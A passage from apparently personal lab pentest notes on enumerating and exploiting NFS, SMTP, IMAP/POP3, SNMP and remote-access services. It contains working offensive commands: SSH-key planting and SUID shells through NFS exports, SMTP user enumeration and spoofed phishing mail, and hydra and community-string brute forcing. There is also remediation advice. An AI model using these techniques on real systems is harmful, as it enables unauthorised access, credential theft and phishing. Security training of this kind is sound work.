sudo -u nfsuser ls -la target-NFS/home/cry0l1t3   # now readable
sudo -u nfsuser cat target-NFS/home/cry0l1t3/.ssh/id_rsa
```

> **This works for every UID except 0.** With **`root_squash`** (the default), root on your machine is mapped to `nobody` on the share — so files owned by **root** stay off-limits, even though you're root locally. HTB's note about not being able to edit `backup.sh` "even as root" is exactly this.

#### Step 5 — Writable export → foothold or privesc

If you can **write** (as yourself or an impersonated UID), look at what the export _is_:

**A user's home directory → plant your SSH key** (the most common NFS foothold):

```bash
# ── ATTACKER MACHINE — acting as the home dir's owner UID ─────
ssh-keygen -t ed25519 -f nfs_key -N ''
sudo -u nfsuser mkdir -p target-NFS/home/cry0l1t3/.ssh
cat nfs_key.pub | sudo -u nfsuser tee -a target-NFS/home/cry0l1t3/.ssh/authorized_keys
sudo -u nfsuser chmod 700 target-NFS/home/cry0l1t3/.ssh
sudo -u nfsuser chmod 600 target-NFS/home/cry0l1t3/.ssh/authorized_keys
ssh -i nfs_key cry0l1t3@<target>
```

The files are created with the user's UID, so SSH accepts them as that user's own (see [[ssh]]).

**`no_root_squash` on the export → root on the target.** Your local root stays root on the share, so a SUID-root binary you create there runs as root on the target. Full steps → [[linux]] (Privesc → NFS).

**SUID shell as another user** (HTB's last example). If you already have a shell on the target as user A, and the export is mounted on the target too, you can become user B:

```bash
# ── ATTACKER MACHINE — as UID of user B ───────────────────────
sudo -u nfsuser cp /bin/bash target-NFS/mnt/nfs/bashB    # copy a shell into the share as B
sudo -u nfsuser chmod u+s target-NFS/mnt/nfs/bashB        # SUID bit → runs as B

# ── TARGET MACHINE — as user A, at the share's local path ─────
/mnt/nfs/bashB -p                                          # -p keeps the elevated UID → whoami = B
```

> Conditions: the share must be mounted **without `nosuid`** on the target (`mount | grep nfs`), and your copied `bash` must be compatible with the target's libraries. If it isn't, use the target's own bash: copy it from the target into the share first, then `chown`/`chmod` it from your side.

#### `/etc/exports` — what the options mean

Read it on a compromised host with `cat /etc/exports` (also `exportfs -v` as root). Format: `<folder> <who>(<options>)`.

```
/mnt/nfs   10.129.14.0/24(rw,sync,no_subtree_check)
/home      *(rw,no_root_squash,insecure)            ← three red flags
```

|Option|Meaning|Risk|
|---|---|---|
|`rw` / `ro`|Read-write / read-only|`rw` = you can plant files|
|`*` or a wide subnet as `<who>`|Who may mount|`*` = anyone who can reach it|
|`root_squash` (default)|Client root → `nobody`|Safe default|
|`no_root_squash`|Client root stays **root**|⚠️ SUID-root → privesc|
|`all_squash`|**Every** client UID → `nobody`|Blocks UID impersonation|
|`secure` (default)|Requests must come from source ports **< 1024** (i.e. root on the client)|Safe default|
|`insecure`|Requests from ports ≥ 1024 accepted — **non-root** users/tools on the client can talk to NFS|⚠️|
|`nohide`|A filesystem mounted _inside_ the export is shared too|⚠️ May expose more than intended|
|`sync` / `async`, `no_subtree_check`|Performance/consistency settings|None for you|

> **Report it:** exports to `*`, `no_root_squash`, and sensitive data (keys, backups) on exports are all findings. Remediation: restrict `<who>` to specific hosts, keep `root_squash`, use NFSv4 with Kerberos (`sec=krb5p`).

---

## Remote Access

### SSH (22)

Rarely the way in by itself — find creds or keys elsewhere first.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -nv <target> 22                        # banner → version (OpenSSH version hints at the OS release)
sudo nmap -sV -p 22 --script ssh-auth-methods <target>   # password allowed, or keys only?
ssh -i id_rsa <user>@<target>             # chmod 600 id_rsa first
```

Using found keys and tunnelling → [[ssh]].

### RDP (3389)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -p 3389 --script rdp-ntlm-info <target>   # leaks hostname, domain, OS build
xfreerdp /u:<user> /p:'<pass>' /v:<target> /dynamic-resolution
nxc rdp <target> -u <user> -p '<pass>'              # test creds without opening a session
```

> **RDP on an odd port?** `-sV` usually identifies it as `ms-wbt-server`. (MSF's `rdp_scanner` / BlueKeep check exist too — ⚠️ OSCP Metasploit limit; BlueKeep also risks crashing the target.)

### WinRM (5985 / 5986)

Windows remote PowerShell. Valid creds for a user in **Remote Management Users** or **Administrators** = a shell.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc winrm <target> -u <user> -p '<pass>'            # "(Pwn3d!)" = you can get a shell
evil-winrm -i <target> -u <user> -p '<pass>'
```

---

## Email (25 / 110 / 143 / 465 / 587 / 993 / 995)

### SMTP (25 / 465 / 587)

SMTP **sends** mail (POP3/IMAP are for reading it, below). For you it's mostly a **username-enumeration** service, sometimes an **open relay**, and a way to **send mail** to users inside the network. It's plaintext unless TLS is used.

|Port|Use|
|---|---|
|**25**|Server-to-server delivery; plaintext, may offer `STARTTLS`|
|**587**|Submission — clients log in (`AUTH`) after `STARTTLS`|
|**465**|SMTPS — TLS from the first byte|

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 25,465,587 <target>
```

```
25/tcp open  smtp    Postfix smtpd                               ← software → searchsploit
|_smtp-commands: mail1.inlanefreight.htb, PIPELINING, SIZE 10240000, VRFY, ETRN, ...
                 ↑ hostname                                          ↑ VRFY allowed → user enum
```

In the `smtp-commands` list look for **`VRFY`** / **`EXPN`** (user enumeration), **`AUTH PLAIN LOGIN`** (login supported) and **`STARTTLS`**.

#### Step 2 — Talk to it by hand

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -nv <target> 25                    # or: telnet <target> 25
#   220 ESMTP Server                  ← banner (software/version if not hidden)
#   EHLO test                         ← list the server's extensions
#   QUIT

openssl s_client -connect <target>:587 -starttls smtp -quiet   # 587 / 25 with STARTTLS
openssl s_client -connect <target>:465 -quiet                  # SMTPS
```

|Command|Does|
|---|---|
|`HELO` / `EHLO <name>`|Start the session (`EHLO` also lists extensions)|
|`VRFY <user>`|Does this mailbox exist?|
|`EXPN <list>`|Expand a mailing list into its members|
|`MAIL FROM:<addr>`|Sender|
|`RCPT TO:<addr>`|Recipient — also usable for user enumeration|
|`DATA`|Start the message body; end it with a line containing only `.`|
|`RSET` / `NOOP` / `QUIT`|Reset / keep alive / leave|

> **Version → exploits.** Old mail servers have well-known RCEs: **OpenSMTPD** < 6.6.2 (CVE-2020-7247), several **Exim** versions. `searchsploit <software> <version>` whenever the banner gives one.

#### Step 3 — Enumerate usernames

Three methods; one usually works even when another is disabled.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# FIRST: sanity check with a name that can't exist
nc -nv <target> 25
#   VRFY root                → 252 2.0.0 root
#   VRFY aaaaaaaaaaaaaaaa    → 252 2.0.0 aaaaaaaaaaaaaaaa   ← same answer = VRFY tells you NOTHING here

# Automated — try each mode (-M VRFY | EXPN | RCPT)
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/Names/names.txt -t <target> -w 15
smtp-user-enum -M RCPT -U users.txt -D inlanefreight.htb -t <target> -w 15
#   -w 15 = wait up to 15 s per reply — slow servers (HTB labs) give false negatives without it
#   -D    = add @domain to each name (needed for RCPT on many servers)

sudo nmap -p 25 --script smtp-enum-users <target>
```

How to read the answers:

|Reply|Meaning|
|---|---|
|`250`|User **exists**|
|`550` / `551` / `553`|User **doesn't exist**|
|`252`|"Can't verify, but I'll accept mail for it" — often returned for **every** name → **unreliable**|
|`502` / `252` for everything|VRFY disabled → try `RCPT` mode|

**`RCPT` method by hand** (works when VRFY is off):

```
EHLO test
MAIL FROM:<test@test.com>
RCPT TO:<cry0l1t3@inlanefreight.htb>     → 250 = exists · 550 = doesn't
RCPT TO:<nosuchuser@inlanefreight.htb>   → compare
```

> **Never trust one tool or one mode** — HTB's server answered `252` for everything, which makes VRFY results meaningless. Add confirmed names to `users.txt` for password attacks (POP3/IMAP/SSH) → [[credentials]].

#### Step 4 — Check for an open relay

An **open relay** forwards mail from anyone to anyone. Attackers use it to send spoofed mail that looks like it comes from inside the company (trusted by its own users and spam filters).

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -p 25 --script smtp-open-relay -v <target>
#   smtp-open-relay: Server is an open relay (16/16 tests)

# Manual: external sender → external recipient
nc -nv <target> 25
#   EHLO test
#   MAIL FROM:<attacker@outside.com>
#   RCPT TO:<someone@another-outside.com>   → 250 = relays (open)  ·  554 Relay access denied = closed
```

> **Report it** — an open relay is a finding on its own (spoofing / phishing / spam). Postfix cause: `mynetworks = 0.0.0.0/0`.

#### Step 5 — Send an email

Useful when a lab user "reads mail" (phishing a link or file), to test spoofing, or to leave proof of an open relay.

```bash
# ── ATTACKER MACHINE — swaks (easiest) ────────────────────────
swaks --server <target> --from it-support@inlanefreight.htb --to mrb3n@inlanefreight.htb \
      --header "Subject: Password reset" --body "Please check http://10.10.14.4/reset"
#   add: --attach @file.docx       --auth-user <u> --auth-password <p>  (port 587)
```

By hand:

```
EHLO inlanefreight.htb
MAIL FROM:<cry0l1t3@inlanefreight.htb>
RCPT TO:<mrb3n@inlanefreight.htb>
DATA
From: <cry0l1t3@inlanefreight.htb>
To: <mrb3n@inlanefreight.htb>
Subject: DB

Hey, the DB creds don't work. Did you change them?
.
QUIT
```

`250 2.0.0 Ok: queued` = accepted. The `.` on its own line ends the message.

#### Postfix config — what to check on a compromised mail server

`/etc/postfix/main.cf` (`grep -v "#" /etc/postfix/main.cf | sed -r "/^\s*$/d"` hides comments and blank lines).

|Setting|Why it matters|
|---|---|
|`mynetworks = …`|Networks allowed to relay without logging in — `0.0.0.0/0` = **open relay**|
|`myhostname` / `mydestination`|Mail domain(s) the server handles|
|`smtpd_banner`|What the `220` banner says (version hidden or not)|
|`disable_vrfy_command = yes`|VRFY off — use RCPT enumeration instead|
|`home_mailbox` / `/var/mail/`|Where mail is stored — read users' mail directly|

### POP3 / IMAP (110 / 143 / 993 / 995)

POP3 and IMAP are how users **read** mail. With a user's credentials you can read their whole mailbox, which often holds passwords, reset links, internal hostnames and notes from colleagues. Without credentials these services give you little beyond a hostname, a version and a banner (banners are worth reading: labs hide custom version strings and flags there).

|Port|Service|Encrypted from the start?|
|---|---|---|
|**110**|POP3|no — plaintext (may offer `STLS` to upgrade)|
|**995**|POP3S|**yes** — TLS|
|**143**|IMAP|no — plaintext (may offer `STARTTLS` to upgrade)|
|**993**|IMAPS|**yes** — TLS|

- **POP3** downloads mail and has basic commands only (list, read, delete). It sees the **inbox only**, with no folders.
- **IMAP** keeps mail on the server in **folders** (`INBOX`, `Sent`, `DEV.DEPARTMENT.INT`…) that you can browse. **Mail outside INBOX is only reachable over IMAP**, so a POP3 session showing 0 messages doesn't mean the mailbox is empty.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 110,143,993,995 <target>
```

```
143/tcp open  imap  Dovecot imapd                              ← software → searchsploit
|_imap-capabilities: ... STARTTLS ... LOGINDISABLED ...          ← no plaintext login on 143
| ssl-cert: Subject: commonName=mail1.inlanefreight.htb/organizationName=Inlanefreight
```

- **`LOGINDISABLED`** on 143 → the server refuses passwords over plaintext. Use **993**, or upgrade with `-starttls` (Step 2).
- **`USER`** in the POP3 capabilities → plain username/password login is supported.
- **`ssl-cert`** → the certificate. It tells you three useful things (see below).
- **Custom banner/version?** `-sV` sometimes shows only a fingerprint. Read the banner by hand in Step 2.

**What to take from the certificate:**

|Field|Example|What you do with it|
|---|---|---|
|`commonName` (CN)|`mail1.inlanefreight.htb`|The server's **hostname / FQDN** → add it to `/etc/hosts`|
|`organizationName` (O)|`Inlanefreight`|Company name → domain guesses, password guesses (`Inlanefreight2026!`)|
|`emailAddress`|`cry0l1t3@inlanefreight.htb`|A **valid username** (`cry0l1t3`) and the **domain** (`inlanefreight.htb`)|

Nmap only shows the short subject. To get the **full** subject, including `emailAddress`:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
openssl s_client -connect <target>:993 </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer
#   subject=C = US, ST = California, O = Inlanefreight, CN = mail1.inlanefreight.htb, emailAddress = cry0l1t3@inlanefreight.htb
#   (works on any TLS port: 995, 465, 443, 3389…)
```

Then use it:

```bash
echo "<target> mail1.inlanefreight.htb inlanefreight.htb" | sudo tee -a /etc/hosts   # name → IP
echo "cry0l1t3" >> users.txt                                                         # for SMTP checks / hydra
```

> **Why `/etc/hosts`?** These are internal names, so your machine can't resolve them on its own. Adding them lets you use the name instead of the IP, and some services (web vhosts, Kerberos, TLS checks) only respond correctly when you connect **by name**.

#### Step 2 — Connect (pick the command by port)

|Port|Tool|Command|
|---|---|---|
|110|netcat (plaintext)|`nc -nv <target> 110`|
|110|openssl (upgrade to TLS)|`openssl s_client -connect <target>:110 -starttls pop3 -quiet`|
|143|netcat (plaintext)|`nc -nv <target> 143`|
|143|openssl (upgrade to TLS)|`openssl s_client -connect <target>:143 -starttls imap -quiet`|
|995|openssl|`openssl s_client -connect <target>:995 -quiet`|
|993|openssl|`openssl s_client -connect <target>:993 -quiet`|

> **`nc` does not work on 993 / 995.** Those ports expect a TLS handshake first, so netcat shows nothing, prints garbage, or gets disconnected. Use `openssl s_client` there.

**What `-starttls` does, and when to use it**

Ports **110 and 143 start in plaintext**. Many servers offer to _switch_ the same connection to TLS: the client sends `STARTTLS` (IMAP) or `STLS` (POP3), and both sides then do the TLS handshake. `-starttls imap` / `-starttls pop3` makes openssl do that switch for you before handing you the session.

- **Use it** on **110 / 143** when the capabilities list `STARTTLS` / `STLS`, and especially when **`LOGINDISABLED`** blocks login over plaintext.
- **Never use it** on **993 / 995**. Those are TLS from the first byte, so there's nothing to upgrade and openssl fails.
- **Shortcut:** if 993 / 995 are open, just use them. Same server, same mailbox, no `-starttls` needed.

**What `-quiet` does**

1. **Hides the certificate / session dump**, so the server's banner is easy to see.
2. **Turns off openssl's own keyboard commands.** In normal interactive mode, a line starting with **`Q`** makes openssl _quit_, and **`R`** makes it _renegotiate_ TLS (also `k`/`K` in OpenSSL 3). Those lines never reach the server. POP3's `QUIT` and `RETR 1` are hit by this. IMAP commands start with a tag (`a1 …`), so IMAP usually escapes it, but use `-quiet` anyway.
3. **Keeps the connection open** if your input ends (it implies `-ign_eof`).

Leave `-quiet` off only when you **want to read the certificate**, or use the `openssl x509` one-liner from Step 1.

> Commands seem ignored? A few servers insist on Windows line endings: add **`-crlf`** to `openssl s_client` (`nc -C` does the same for netcat).

**What a successful connection looks like (the part that isn't obvious):**

```
$ openssl s_client -connect 10.129.x.x:993 -quiet
depth=0 CN = dev.inlanefreight.htb ...            ← certificate checks (stderr), ignore
verify error:num=18:self-signed certificate        ← normal in labs, ignore
* OK [CAPABILITY IMAP4rev1 ... AUTH=PLAIN] HTB{...} ← BANNER: you're connected, server is waiting
█                                                   ← no prompt: the cursor just sits here
```

There is **no prompt and no login screen**. You are now talking directly to the mail server: type a protocol command and press Enter. Nothing logs you in automatically. **Your credentials go into the `LOGIN` command (IMAP) or `USER` + `PASS` (POP3)**, and that works the same over `nc` and `openssl s_client`. POP3's banner looks like `+OK <banner text>`.

#### Step 3 — IMAP by hand

**Every command starts with a tag**, which can be any label (`a1`, `a2`…). The server ends its answer with the same tag plus a status:

|Reply|Meaning|
|---|---|
|`a1 OK …`|Worked|
|`a1 NO …`|Understood but refused: wrong password, folder doesn't exist|
|`a1 BAD …`|**Syntax error**: missing tag, missing argument, typo in the command|
|`* …`|Untagged lines = the actual data (folders, counts, message text)|

**Before login** (works with no credentials):

|Command|Does|
|---|---|
|`a1 CAPABILITY`|What the server supports (`STARTTLS`, `LOGINDISABLED`, `AUTH=PLAIN`…)|
|`a1 STARTTLS`|Upgrade to TLS. Can't be typed by hand in `nc`; use `openssl -starttls imap`|
|`a1 LOGIN <user> <pass>`|**Log in**, e.g. `a1 LOGIN robin robin`. Quote odd passwords: `a1 LOGIN robin "p@ss w0rd"`|
|`a1 NOOP`|Do nothing (keep-alive / is it still there?)|
|`a1 LOGOUT`|Quit|

**After login:**

|Command|Does|
|---|---|
|`a2 LIST "" "*"`|List **all** folders (`"%"` instead of `"*"` = top level only)|
|`a3 STATUS INBOX (MESSAGES UNSEEN)`|Message count of a folder **without opening it**|
|`a4 EXAMINE INBOX`|Open a folder **read-only** (preferred: doesn't change anything)|
|`a4 SELECT INBOX`|Open a folder read-write. Reply shows `* N EXISTS` = N messages|
|`a5 SEARCH ALL`|Numbers of all messages in the open folder|
|`a5 SEARCH FROM "admin"` / `SEARCH TEXT "password"`|Find messages by sender / content|
|`a6 FETCH 1:* (FLAGS ENVELOPE)`|Overview of every message: date, subject, from, to|
|`a6 FETCH 1 (BODY.PEEK[HEADER.FIELDS (FROM TO SUBJECT DATE)])`|Selected headers of message 1|
|`a7 FETCH 1 BODY.PEEK[]`|**Full message 1** (headers + text) **without** marking it read|
|`a7 FETCH 1 BODY[]`|Same, but sets the `\Seen` flag|
|`a7 FETCH 1 BODY.PEEK[TEXT]`|Body only|
|`a8 CLOSE`|Close the folder|
|`a9 LOGOUT`|Quit|

> **Don't use** `STORE`, `EXPUNGE`, `DELETE`, `RENAME` on a target: they change or destroy mail.

**FETCH needs two arguments: _which_ messages and _what_ to fetch.** `FETCH 1:*` alone → `BAD Error in IMAP command FETCH: Invalid arguments`. _Which:_ `1` · `1:3` · `1:*` (all). _What:_ `ALL`, `ENVELOPE`, `BODY[]`, `BODY.PEEK[HEADER]`…

> **Correction to the HTB table:** `FETCH <ID> all` returns only the message's **flags, date, size and envelope** (from/to/subject), not the text. Use **`FETCH <ID> BODY[]`** (or `BODY.PEEK[]`) to read the message itself.

**Reading `LIST` output:**

```
* LIST (\Noselect \HasChildren) "." DEV                ← container only, can't be opened
* LIST (\Noselect \HasChildren) "." DEV.DEPARTMENT     ← container only
* LIST (\HasNoChildren) "." DEV.DEPARTMENT.INT         ← real folder → open this
* LIST (\HasNoChildren) "." INBOX
          ↑ flags            ↑ separator  ↑ full folder name (use exactly this)
```

- **`\Noselect`** = just a parent in the tree. `SELECT` on it fails, so open the leaf folders.
- Use the **full name** from the last column and spell it exactly: `DEV.DEPARMENT.INT` (typo) → `NO Mailbox doesn't exist`.
- Names with spaces need quotes: `a4 EXAMINE "Sent Items"`.
- After `EXAMINE`/`SELECT`, `* 0 EXISTS` = empty folder, so move on to the next one. **Check every folder, not just INBOX.**

**Full example (HTB lab, `robin:robin`):**

```
$ openssl s_client -connect <target>:993 -quiet
* OK [CAPABILITY ...] <banner>                             ← read the banner
a1 LOGIN robin robin
a1 OK Logged in
a2 LIST "" "*"
* LIST (\HasNoChildren) "." DEV.DEPARTMENT.INT
* LIST (\HasNoChildren) "." INBOX                          ...
a3 EXAMINE INBOX
* 0 EXISTS                                                 ← empty
a4 EXAMINE DEV.DEPARTMENT.INT
* 1 EXISTS                                                 ← one message
a5 FETCH 1 (BODY.PEEK[HEADER.FIELDS (FROM TO SUBJECT)])    ← From: = sender's address
a6 FETCH 1 BODY.PEEK[]                                     ← full message text
a7 LOGOUT
```

#### Step 4 — POP3 by hand

**No tags.** Replies start with **`+OK`** (worked) or **`-ERR`** (failed). Remember `-quiet` with openssl, or `RETR` and `QUIT` get swallowed.

**Before login:**

|Command|Does|
|---|---|
|`CAPA`|What the server supports (`USER`, `STLS`, `SASL`…)|
|`STLS`|Upgrade to TLS. Use `openssl -starttls pop3` instead of typing it|
|`USER robin`|Username|
|`PASS robin`|Password → `+OK Logged in.`|
|`QUIT`|Quit|

**After login:**

|Command|Does|
|---|---|
|`STAT`|Message count + total size (`+OK 1 3661`)|
|`LIST`|Each message's number and size|
|`UIDL`|Each message's unique ID|
|`TOP 1 0`|**Headers only** of message 1 (`TOP 1 10` = headers + first 10 lines)|
|`RETR 1`|Read message 1 in full|
|`NOOP`|Keep-alive|
|`RSET`|Undo any `DELE` in this session|
|`QUIT`|Quit|

> **Avoid `DELE`.** Mail marked for deletion is removed when you `QUIT`.

#### Step 5 — curl (non-interactive, easiest for scripts and notes)

How curl maps to IMAP:

- **URL path = folder.** No folder in the URL → curl lists the folders.
- **`;UID=<n>` after the folder** → curl reads that message.
- **`-X '<command>'`** (capital **X**) → curl sends that raw command instead. Commands that work _inside_ a folder (`SEARCH`, `FETCH`) need the folder in the URL. **Don't combine `-X` with `;UID=`**, because the `-X` command replaces the read.
- `-k` accepts the self-signed certificate. Plaintext ports: `imap://` / `pop3://`. Add `--ssl-reqd` to force a STARTTLS upgrade on them.

```bash
# ── ATTACKER MACHINE — IMAP ───────────────────────────────────
curl -k 'imaps://<target>/' --user robin:robin                                   # list folders
curl -k 'imaps://<target>/' --user robin:robin -X 'STATUS DEV.DEPARTMENT.INT (MESSAGES)'  # count, without opening
curl -k 'imaps://<target>/DEV.DEPARTMENT.INT' --user robin:robin -X 'UID SEARCH ALL'      # → * SEARCH 1
curl -k 'imaps://<target>/DEV.DEPARTMENT.INT;UID=1' --user robin:robin           # read message 1
curl -k 'imaps://<target>/DEV.DEPARTMENT.INT;UID=1;SECTION=HEADER' --user robin:robin   # headers only
curl -k 'imaps://<target>/Sent%20Items;UID=1' --user robin:robin                 # spaces → %20
curl -k -v 'imaps://<target>/' --user robin:robin 2>&1 | grep '^< '               # banner + raw server replies

# ── ATTACKER MACHINE — POP3 (inbox only) ──────────────────────
curl -k 'pop3s://<target>/' --user robin:robin                # list messages (number + size)
curl -k 'pop3s://<target>/1' --user robin:robin               # read message 1
curl -k 'pop3s://<target>/' --user robin:robin -X 'TOP 1 0'   # headers of message 1
curl -k 'pop3s://<target>/' --user robin:robin -X 'UIDL'
curl -k -v 'pop3s://<target>/' --user robin:robin 2>&1 | grep '^< '   # banner (custom version strings show here)
```

> `UID SEARCH` returns **UIDs**, which is what `;UID=` expects. Plain `SEARCH` returns sequence numbers, which usually match in a small lab mailbox but not always.

#### Troubleshooting

|Symptom|Cause|Fix|
|---|---|---|
|`nc` on 993/995 shows nothing or disconnects|TLS port|`openssl s_client -connect <target>:993 -quiet`|
|Connected, but nothing happens|There is no prompt: the server waits for you|Type `a1 LOGIN user pass` (IMAP) / `USER user` (POP3)|
|`BAD Error in IMAP command …`|Missing tag, or missing argument (`FETCH 1:*` with no item)|`a5 FETCH 1 BODY[]`|
|`NO Mailbox doesn't exist`|Typo or wrong case in folder name|Copy the name from `LIST`|
|`SELECT` fails on a listed folder|Folder is `\Noselect` (container only)|Open its child folder|
|`* 0 EXISTS` / POP3 `+OK 0 0`|Folder (or inbox) is empty|Check every other folder over **IMAP**|
|`Plaintext authentication disallowed` / `LOGINDISABLED`|Logging in on 143/110 without TLS|`-starttls imap` / `-starttls pop3`, or use 993/995|
|`NO [AUTHENTICATIONFAILED]` / `-ERR [AUTH] …`|Wrong credentials|Recheck; try `hydra -e nsr` (below)|
|openssl session closes on `QUIT` / `RETR` does nothing|openssl ate a line starting with `Q`/`R`|Add `-quiet`|
|curl `(5) Unsupported proxy syntax`|Lowercase `-x` = **proxy** option|Capital **`-X`**|
|curl `(21) Quote command returned error`|Command needs a folder, or server rejected it|Put the folder in the URL|
|curl `(67) Select failed`|Folder is `\Noselect`, or misspelled|Use the full leaf name from the folder list|
|curl `(78) Remote file not found`|No message with that UID in that folder (e.g. empty INBOX)|`UID SEARCH ALL` in the right folder first|

Look for: passwords and keys, password-reset links, internal hostnames/IPs, usernames and email addresses (From/To/CC lines), what each user works on, and banners/version strings.

#### Credentials for mail

No password yet? Usernames from SMTP enumeration, the certificate's email address, or other services can be tried here:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hydra -L users.txt -e nsr imap://<target>            # -e n: empty · s: password = username · r: reversed username
hydra -L users.txt -P passwords.txt -f imaps://<target>
hydra -L users.txt -P passwords.txt -f pop3s://<target>
```

> **`-e nsr` is a fast first try.** "Password = username" (HTB's `robin:robin`) is common in labs. Check the lockout policy before larger lists → [[credentials]].

#### Dovecot config — what to check on a compromised mail server

Dovecot is the usual Linux IMAP/POP3 server: `/etc/dovecot/dovecot.conf` and `/etc/dovecot/conf.d/` (`10-auth.conf`, `10-logging.conf`). Mail itself lives in `/var/mail/<user>` or `~/Maildir/`.

|Setting|Why it matters|
|---|---|
|`auth_debug_passwords = yes` / `auth_verbose_passwords = …`|**Passwords written to the log** → `grep -ri pass /var/log/mail.log /var/log/dovecot*`|
|`auth_debug` / `auth_verbose`|Verbose auth logging (usernames, failure reasons)|
|`auth_anonymous_username`|Anonymous (SASL ANONYMOUS) login is configured|
|`disable_plaintext_auth = no`|Passwords accepted over unencrypted 110/143, so they can be sniffed|

---

## SNMP (161/UDP · traps 162/UDP)

SNMP monitors and manages network devices (routers, switches, servers, printers, IoT). It's **UDP, so TCP-only scans miss it** — always run a UDP sweep. A guessable community string turns it into a goldmine: system info, running processes, **process arguments (where passwords leak)**, installed software, listening ports, local users, and sometimes device configs.

How it talks:

- **161/udp** — the client queries the agent, and can also **set** values if the string is read-write.
- **162/udp** — _traps_: the agent pushes an alert to the client **unrequested** when an event fires. Less useful to you, but worth noting if 162 is open.

### Versions — only v1 / v2c are easy wins

|Version|Security|What it means for you|
|---|---|---|
|**v1**|No authentication, no encryption|First version; still on small/old networks. Read and modify freely once you know the string|
|**v2c**|"community-based" — security on par with v1|The common one. The community string is sent in **plaintext** → sniffable|
|**v3**|Username+password auth **and** encryption (pre-shared key)|Much harder: `onesixtyone` can't crack it; you need valid creds. More config options, so admins avoid migrating to it|

> **161 open but no community string works?** Suspect **SNMPv3** — it uses user/password instead of a community string, so community brute-forcing finds nothing.

### Community strings = passwords

A community string decides whether a request is allowed to read (or write) the data. `public` (read-only) and `private` (read-write) are the classic defaults, but admins **rename them arbitrarily** — often after the hostname, sometimes with added symbols to obscure them. In a large estate the names usually follow a **pattern**, so custom wordlists (e.g. built with `crunch`) can guess them. So: brute-force the string first, then query with it.

### MIB / OID — why `snmpwalk` output looks the way it does

SNMP data is a **tree**. An **OID** (Object Identifier) is a dotted-number path to one node — the longer the chain, the more specific the value (`1.3.6.1.2.1.1.1.0` = system description). The **MIB** (Management Information Base) is the text map that names those nodes, their type, access rights and meaning; it holds no data itself, just the layout. You don't need the theory — just know the handful of OIDs below pull the useful stuff, and that `iso.3.6.1…` in output is the same as `.1.3.6.1…`.

### Step 1 — Find a community string

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt <target>   # brute the community NAME
#   10.129.14.128 [public] Linux htb 5.11.0-37-generic ...   ← string found = "public"
```

### Step 2 — Walk it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
snmpwalk -v2c -c public <target>                         # everything the view allows
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.1           # system info (OS, contact, hostname, location)
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.4.2.1.2  # running process names
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.4.2.1.5  # process ARGUMENTS ← creds hide here
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.6.3.1.2  # installed software packages
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.1.4.0    # kernel boot line
snmpwalk -v2c -c public <target> 1.3.6.1.4.1.77.1.2.25   # Windows user accounts
snmp-check <target> -c public                            # same data, human-readable summary
```

Useful OIDs at a glance:

|OID|Returns|
|---|---|
|`1.3.6.1.2.1.1.1.0`|OS / kernel string (→ version for `searchsploit`)|
|`1.3.6.1.2.1.1.4.0`|**sysContact** — an admin email (`mrb3n@inlanefreight.htb` → username + domain)|
|`1.3.6.1.2.1.1.5.0`|**sysName** — hostname|
|`1.3.6.1.2.1.1.6.0`|sysLocation — free-text location|
|`1.3.6.1.2.1.25.4.2.1.2`|running process names|
|`1.3.6.1.2.1.25.4.2.1.5`|**process command-line arguments — passwords leak here**|
|`1.3.6.1.2.1.25.6.3.1.2`|installed software packages|
|`1.3.6.1.4.1.77.1.2.25`|Windows usernames|

### Step 3 — braa (fast OID brute, once you have the string)

`snmpwalk` is thorough but slow; `braa` hammers a whole OID subtree quickly — handy for sweeping many values or many hosts.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo apt install braa
braa <community>@<target>:.1.3.6.*          # syntax
braa public@<target>:.1.3.6.*
#   10.129.14.128:20ms:.1.3.6.1.2.1.1.4.0:mrb3n@inlanefreight.htb   ← same data, faster
```

> **Process arguments are the prize.** `1.3.6.1.2.1.25.4.2.1.5` shows the full command line of every running process — scripts, cron jobs and services frequently pass passwords as arguments (`--password=…`, DB connection strings, backup creds), and SNMP hands them to you unauthenticated. **Always walk this OID.**

> **sysContact = a free username.** The contact email (`mrb3n@inlanefreight.htb`) gives a valid username and the mail domain — straight into `users.txt` and `/etc/hosts`.

### snmpd.conf — dangerous settings (on a compromised host)

The SNMP daemon's config is `/etc/snmp/snmpd.conf` (`grep -v "#" /etc/snmp/snmpd.conf | sed -r '/^\s*$/d'`). It defines the listen address, community strings, which part of the OID tree each string can see, and authentication.

|Setting|Why it matters to you|
|---|---|
|`rocommunity <string> [src]`|**Read-only** community string (the one you brute-force) and who may use it|
|`rwcommunity <string> [src]`|**Read-write** community — set values across the **whole** OID tree; if no source IP is bound, from **anywhere**|
|`rwcommunity6 <string> [src]`|Same as `rwcommunity`, over IPv6|
|`rwuser noauth`|Full read-write OID tree access with **no authentication** — critical|
|`agentaddress`|Where it listens: `127.0.0.1` = localhost only (reach it after a shell/pivot); `0.0.0.0` / a public IP = exposed to the network|
|`rouser <user> authpriv`|An SNMPv3 user requiring auth+privacy (the hardened setup)|

> **Report it:** SNMPv1/v2c with a default or guessable community, any write access (`rwcommunity` / `rwuser noauth`), and the agent exposed beyond localhost are all findings. Remediation: move to SNMPv3 with auth+privacy (`authpriv`), restrict community strings to specific management IPs, and bind the agent to `127.0.0.1` where remote polling isn't needed.

---

## LDAP (389 / 636)

Active Directory domain controllers expose it; anonymous bind sometimes dumps the directory.

```bash
